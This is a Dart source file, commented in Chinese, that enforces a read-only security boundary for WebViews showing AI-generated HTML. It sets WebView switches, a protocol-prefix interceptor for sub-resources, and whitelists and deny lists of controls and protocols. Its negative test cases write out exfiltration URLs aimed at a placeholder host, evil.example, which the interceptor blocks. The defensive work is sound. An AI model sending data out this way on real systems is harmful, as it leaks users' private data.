/// 按需视图的安全边界（契约 `09` §9.6.2 表第 1、2、5 条；验收 E6、E7、E10）。
///
/// ## 六条现行要求里，本文件负责三条
///
/// | # | 要求 | 验收 |
/// |---|---|---|
/// | 1 | WebView 安全四开关 + **不注册任何 `JavaScriptHandler`** | E6 |
/// | 2 | `shouldInterceptRequest` 拒绝一切非 inline 子资源 | E7 |
/// | 5 | 只读边界：视图内无提交/保存/删除控件、无回传动作协议 | E10 |
///
/// （第 3 条容器三件套归 `on_demand_view_container.dart`；
/// 第 4 条生成契约归提示词资产；第 6 条生命周期归会话 entries。）
///
/// ## 为什么这四条开关必须一起设（§9.6.2 第 1 条原文）
///
/// > `allowFileAccess=false`、`allowContentAccess=false`、
/// > `allowUniversalAccessFromFileURLs=false`、`baseUrl=null`；
/// > 且**不注册任何 `JavaScriptHandler`**（DOM 之外无通道，
/// > 无与 App 的双向 JS bridge；JS 保持开启）
///
/// 四条里漏一条的后果各不相同，但都指向同一件事：
///
/// | 漏掉的开关 | 后果 |
/// |---|---|
/// | `allowFileAccess` | 模型生成的 HTML 能读 `file://` 下的任意本地文件（包括密钥与数据库） |
/// | `allowContentAccess` | 能读 `content://` 下的其他应用数据 |
/// | `allowUniversalAccessFromFileURLs` | 从 `file://` 起的页面能跨源发 XHR，把本地内容外传 |
/// | `baseUrl=null` 之外给了真实 base | 相对路径能指向真实网络地址 |
/// | 注册了 `JavaScriptHandler` | JS 能直接调 App 侧方法——那就是一条**双向桥**，与「只读」互斥 |
///
/// **JS 本身要保持开启**：视图是 HTML，关掉 JS 会让图表一类完全不可用。
/// 「关 JS」不是这条纪律的解法，「不给 JS 通道」才是。
library;

/// WebView 的四条安全开关（§9.6.2 第 1 条）。
///
/// **这是不可配的常量**：契约给的是「必须这样」，不是「建议这样」。
/// 做成 const 而不是构造参数，是为了让「改成 true」在 diff 里一眼可见。
class WebViewSecuritySwitches {
  const WebViewSecuritySwitches._();

  /// 视图能否读 `file://`。**必须 false。**
  static const bool allowFileAccess = false;

  /// 视图能否读 `content://`。**必须 false。**
  static const bool allowContentAccess = false;

  /// 从 `file://` 起的页面能否跨源访问。**必须 false。**
  static const bool allowUniversalAccessFromFileURLs = false;

  /// `baseUrl`。**必须 null**（不给相对路径任何真实解析基准）。
  static const String? baseUrl = null;

  /// JS 是否开启。**必须 true**（关掉会让图表一类不可用）。
  static const bool javaScriptEnabled = true;

  /// 注册的 `JavaScriptHandler` 数量。**必须 0。**
  ///
  /// 它不是「当前数量」而是**契约常量**：任何 > 0 的实现都违反 E6。
  /// 生产代码里不该有 `addJavascriptInterface` / `registerJavascriptHandler`
  /// 的调用点，由单测扫描断言。
  static const int javaScriptHandlerCount = 0;

  /// 四开关是否全部正确。
  bool get isCompliant =>
      !allowFileAccess &&
      !allowContentAccess &&
      !allowUniversalAccessFromFileURLs &&
      baseUrl == null &&
      javaScriptEnabled &&
      javaScriptHandlerCount == 0;

  /// 唯一的合规实例（供断言 `isCompliant`）。
  static const WebViewSecuritySwitches compliant =
      WebViewSecuritySwitches._();
}

/// 一条子资源请求的判定结果（§9.6.2 第 2 条；E7）。
enum ResourceVerdict {
  /// inline（`data:` / 内嵌样式与脚本），允许。
  allowInline('allow-inline'),

  /// 非 inline 的外部资源，**拒绝**。
  blockExternal('block-external'),

  /// `blob:` / `about:` 一类无网络来源的本地 URL，允许。
  allowLocalScheme('allow-local-scheme');

  const ResourceVerdict(this.wire);

  final String wire;

  bool get isAllowed =>
      this == allowInline || this == allowLocalScheme;
}

/// 子资源拦截器（§9.6.2 第 2 条）。
///
/// ## 为什么必须拦子资源，不能只拦主框架
///
/// 原文：「`shouldOverrideUrlLoading` 只拦主框架导航，拦不住
/// `<img src=http://…>`、`fetch()`、XHR 三种负例」。
///
/// 这三条负例的共同点是：**它们都不是「导航」**，
/// 所以只拦导航的钩子对它们完全无效——
/// 一张 `<img src="http://evil/x.png?d=...">` 就能把页面上的数据外传。
///
/// 本判定器的全部判据都是**协议前缀比对**，不含任何内容分析。
abstract final class ResourceInterceptor {
  /// 允许的「无网络来源」协议前缀。
  static const List<String> localSchemePrefixes = <String>[
    'data:',
    'blob:',
    'about:',
    // `javascript:` 是内联执行，不产生网络请求。
    'javascript:',
  ];

  /// 判定一条子资源 URL。
  ///
  /// **空串 / null 视为 inline**：那是内嵌样式或脚本里的相对引用，
  /// 在 `baseUrl=null` 下无法解析成真实地址。
  static ResourceVerdict judge(String? url) {
    if (url == null || url.isEmpty) return ResourceVerdict.allowInline;
    final String lower = url.toLowerCase().trim();
    for (final String prefix in localSchemePrefixes) {
      if (lower.startsWith(prefix)) {
        return prefix == 'data:'
            ? ResourceVerdict.allowInline
            : ResourceVerdict.allowLocalScheme;
      }
    }
    // 其余一律拒绝：`http:` / `https:` / `file:` / `content:` / `ftp:` …
    return ResourceVerdict.blockExternal;
  }

  /// 三种负例的判定（§9.6.2 第 2 条点名的三种）。
  static Map<String, ResourceVerdict> namedNegativeCases() =>
      <String, ResourceVerdict>{
        // `<img src="http://...">`
        'img-src-external': judge('http://evil.example/x.png?d=secret'),
        // `fetch('https://...')`
        'fetch-external': judge('https://evil.example/api'),
        // XHR
        'xhr-external': judge('https://evil.example/collect'),
      };
}

/// 视图内控件的只读边界（§9.6.2 第 5 条；E10）。
///
/// 原文：
///
/// > 视图内**无提交/保存/删除等写业务控件**、无回传动作协议，
/// > 视图内交互只改变本次查看状态；显式「存入资料库」走
/// > `file_library` 管线，不让 WebView 自己写库
///
/// 这条的可执行形式是：**控件类型的闭集**。
/// 不是「禁止某些按钮」——那要靠人判断；而是「只允许这几类控件」。
abstract final class ReadOnlyBoundary {
  /// 允许出现在视图内的控件（**只改本次查看状态**）。
  static const List<String> allowedControls = <String>[
    'chart',
    'metric',
    'compare',
    'callout',
    'steps',
    'table',
    'tab-switch',
    'zoom',
    'scroll',
  ];

  /// 明令禁止的写业务控件（§9.6.2 第 5 条）。
  static const List<String> forbiddenControls = <String>[
    'submit',
    'save',
    'delete',
    'create',
    'update',
    'send',
    'confirm-write',
    'import',
    'upload',
  ];

  /// 明令禁止的回传协议（视图不能自己调 App 侧动作）。
  ///
  /// **清单里刻意保持原样大小写**：它们是要被 `grep` 的字面量
  /// （`postMessage-to-host` 这种驼峰是 Web 侧的常见写法）。
  /// 比对时统一转小写，避免大小写差异造成漏判。
  static const List<String> forbiddenActionProtocols = <String>[
    'app://action',
    'dsh://invoke',
    'javascript-handler',
    'postMessage-to-host',
  ];

  /// 该控件名是否被允许。
  static bool isControlAllowed(String control) {
    final String lower = control.toLowerCase();
    if (forbiddenControls.contains(lower)) return false;
    return allowedControls.contains(lower);
  }

  /// 该动作协议是否被禁止。
  ///
  /// **两侧都转小写**：清单里 `postMessage-to-host` 是驼峰，
  /// 只转调用方一侧会让它永远匹配不到——那是一条静默的漏判。
  static bool isActionProtocolForbidden(String protocol) {
    final String lower = protocol.toLowerCase();
    return forbiddenActionProtocols.any(
      (String p) => p.toLowerCase() == lower,
    );
  }

  /// 「存入资料库」走哪条管线（**不让 WebView 自己写库**）。
  static const String saveToLibraryPipeline = 'file_library';
}

/// 按需视图的一次渲染请求（供容器与判定器共用）。
class OnDemandViewRequest {
  const OnDemandViewRequest({
    required this.viewId,
    required this.html,
    required this.toolCallId,
    required this.toolResultId,
    required this.createdAt,
  });

  /// 视图 id（与 `html_view` 工件 id 一致，§9.6.2 第 6 条）。
  final String viewId;

  /// 模型生成的 HTML 正文。
  final String html;

  /// 关联的工具调用 id（**必填**：工件要与 toolCall 成对）。
  final String toolCallId;

  /// 关联的工具结果 id（**必填**）。
  final String toolResultId;

  final DateTime createdAt;

  /// 体积（字节）。
  int get byteSize => html.length;

  /// 是否超显著上限（§9.3.5「显著超限（如 > 64 KiB）整块降级为代码显示」）。
  bool get exceedsHardLimit => byteSize > 64 * 1024;

  /// 是否超建议上限（§9.3.5「建议 ≤ 4 KiB、40 节点」）。
  bool get exceedsSoftLimit => byteSize > 4 * 1024;

  /// 形态校验：关联 id 必须齐全（§9.6.2 第 6 条「与对应 toolCall/toolResult
  /// 成对并保留关联 ID」）。
  bool get hasPairedReferences =>
      toolCallId.isNotEmpty && toolResultId.isNotEmpty;

  Map<String, Object?> toJson() => <String, Object?>{
    'viewId': viewId,
    'toolCallId': toolCallId,
    'toolResultId': toolResultId,
    'createdAt': createdAt.toIso8601String(),
    'byteSize': byteSize,
    'exceedsSoftLimit': exceedsSoftLimit,
    'exceedsHardLimit': exceedsHardLimit,
  };
}

/// 视图的渲染结局（§9.3.5 的降级纪律）。
enum ViewRenderOutcome {
  /// 正常渲染。
  rendered('rendered'),

  /// 超显著上限 → 整块降级为代码显示（**不崩溃**）。
  degradedToCode('degraded-to-code'),

  /// 解析失败 → 单块降级为原始代码，**不影响消息其余部分、不重发请求**。
  degradedOnParseFailure('degraded-on-parse-failure'),

  /// 缺关联 id → 不渲染（工件与 toolCall 不成对）。
  rejectedUnpaired('rejected-unpaired');

  const ViewRenderOutcome(this.wire);

  final String wire;

  bool get shouldRender => this == rendered;
}

/// 视图渲染的裁决器（§9.3.5 + §9.6.2）。
abstract final class ViewRenderer {
  /// 判定一次渲染。
  ///
  /// 顺序不可换：缺关联 → 硬超限 → 正常。
  /// **「缺关联」排在硬超限之前**：一个 100 KiB 且缺关联的视图，
  /// 该报「不成对」而不是「太大了」——前者是数据错误，后者是体量问题。
  static ViewRenderOutcome judge({
    required OnDemandViewRequest request,
    required bool parseSucceeded,
  }) {
    if (!request.hasPairedReferences) {
      return ViewRenderOutcome.rejectedUnpaired;
    }
    if (request.exceedsHardLimit) {
      return ViewRenderOutcome.degradedToCode;
    }
    if (!parseSucceeded) {
      return ViewRenderOutcome.degradedOnParseFailure;
    }
    return ViewRenderOutcome.rendered;
  }
}
